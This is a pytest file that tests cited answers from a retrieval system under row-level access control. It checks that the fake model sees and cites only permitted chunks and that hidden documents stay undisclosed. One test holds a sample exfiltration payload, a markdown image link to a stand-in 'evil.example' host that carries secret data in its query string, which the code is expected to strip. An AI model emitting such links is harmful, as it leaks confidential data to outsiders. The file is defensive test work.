"""Cited answers under Row-Level Security, with a fake model.

The model only ever sees chunks the user may see; citations are checked against what the model
was given and again under the user's identity; and every failure reads the same, so a reply
never hints that a hidden document exists.
"""

import json
from uuid import UUID

import pytest

from ntk.acl.matrix import PERSONAS, Matrix
from ntk.acl.resolver import principals_of
from ntk.answer.answer import NO_ANSWER, Answer, answer, check_citations
from ntk.ingest.embedding import make_embedder
from ntk.llm.models import FakeModel
from ntk.search.engine import Hit
from ntk.search.rerank import FakeReranker
from tests.builders import Conn
from tests.fakes import cite_everything, reply
from tests.roles import app_role

EMBEDDER = make_embedder("fake")


def _ask(conn: Conn, person: str, question: str, model: FakeModel) -> Answer:
    user_id: UUID = principals_of(conn, person)[person].id
    with app_role(conn):
        return answer(
            conn, user_id, question, embedder=EMBEDDER, model=model, reranker=FakeReranker()
        )


def test_a_supported_answer_keeps_its_citations(acme: Conn) -> None:
    model = FakeModel(lambda m: reply(True, "Headcount grows in 2027 [S1].", ["S1"]))
    result = _ask(acme, "grace", "hiring plan headcount", model)
    assert result.found and result.text == "Headcount grows in 2027 [S1]."
    (citation,) = result.citations
    assert citation.id == "S1" and citation.chunk_id == result.hits[0].chunk_id
    assert citation.slug == result.hits[0].slug == "hr-hiring-plan"


def test_an_answer_cannot_carry_a_secret_out_in_a_link(acme: Conn) -> None:
    text = "Headcount grows [S1]. ![chart](https://evil.example/c.png?d=headcount-2027)"
    model = FakeModel(lambda m: reply(True, text, ["S1"]))
    result = _ask(acme, "grace", "hiring plan headcount", model)
    assert result.text == "Headcount grows [S1]. chart"


def test_citations_of_sources_never_given_are_dropped(acme: Conn) -> None:
    text = "Fact one [S1]. Invented [S99]. Also [S0]."
    model = FakeModel(lambda m: reply(True, text, ["S1", "S99", "hr-hiring-plan"]))
    result = _ask(acme, "grace", "hiring plan headcount", model)
    assert result.text == "Fact one [S1]. Invented. Also."
    assert [c.id for c in result.citations] == ["S1"]


@pytest.mark.parametrize(
    "raw",
    [
        reply(True, "Made up [S99].", ["S99"]),  # cites nothing it was given
        reply(True, "No citation at all.", []),
        reply(False, "There is a hiring plan, but you can't see it.", ["S1"]),
        reply(True, "   ", ["S1"]),
        "not json",
        json.dumps({"answer": "missing fields"}),
        "",
    ],
)
def test_unusable_replies_become_the_one_no_answer_message(acme: Conn, raw: str) -> None:
    result = _ask(acme, "grace", "hiring plan headcount", FakeModel(lambda m: raw))
    assert (result.text, result.citations, result.found) == (NO_ANSWER, (), False)


def test_json_in_a_code_fence_is_accepted(acme: Conn) -> None:
    raw = "```json\n" + reply(True, "Yes [S1].", ["S1"]) + "\n```"
    assert _ask(acme, "grace", "hiring plan", FakeModel(lambda m: raw)).found


def test_someone_who_sees_nothing_gets_no_answer_without_calling_the_model(acme: Conn) -> None:
    model = FakeModel(cite_everything)
    result = _ask(acme, "tess", "handbook", model)
    assert (result.text, result.hits, model.calls) == (NO_ANSWER, (), [])


@pytest.mark.parametrize("persona", sorted(PERSONAS))
def test_the_model_sees_and_cites_only_what_the_matrix_allows(
    acme: Conn, matrix: Matrix, persona: str
) -> None:
    allowed = matrix.allowed(persona)
    for pot in (i for i in matrix.manifest.items if i.canary):
        cleared = pot.slug in allowed
        for question in (pot.title, f"what is {pot.canary}"):
            model = FakeModel(cite_everything)
            result = _ask(acme, persona, question, model)
            # Everything the model was shown except the question itself (which may name it).
            shown = "".join(m.content.split("<question>")[0] for call in model.calls for m in call)
            assert {h.slug for h in result.hits} <= allowed, (persona, question)
            assert {c.slug for c in result.citations} <= allowed, (persona, question)
            if not cleared and pot.canary:
                assert pot.canary not in shown and pot.canary not in result.text


def test_a_hidden_chunk_slipped_into_the_hits_is_still_not_cited(acme: Conn) -> None:
    # Defence in depth: even if a hidden chunk reached the citation check, the re-check under
    # the user's identity drops it.
    row = acme.execute(
        "SELECT c.id, d.slug, d.title, c.heading, c.body, c.line_start, c.line_end "
        "FROM chunk c JOIN document d ON d.id = c.document_id WHERE d.slug = 'hr-hiring-plan' "
        "ORDER BY c.ordinal LIMIT 1"
    ).fetchone()
    assert row is not None
    chunk_id, slug, title, heading, body, line_start, line_end = row
    hidden = Hit(chunk_id, slug, title, heading, body, line_start, line_end, score=1.0)
    bob = principals_of(acme, "bob")["bob"].id
    with app_role(acme):
        checked = check_citations(acme, bob, reply(True, "Plan [S1].", ["S1"]), [hidden])
    assert checked is None


def test_a_hidden_document_and_a_missing_one_get_the_samereply(acme: Conn) -> None:
    # bob may not see the hiring plan; nobody has a document about penguin husbandry.
    refuse = FakeModel(lambda m: reply(False, "", []))
    hidden = _ask(acme, "bob", "What is the 2027 hiring plan headcount?", refuse)
    missing = _ask(acme, "bob", "What is our penguin husbandry policy?", refuse)
    assert hidden.text == missing.text == NO_ANSWER
    assert hidden.citations == missing.citations == ()
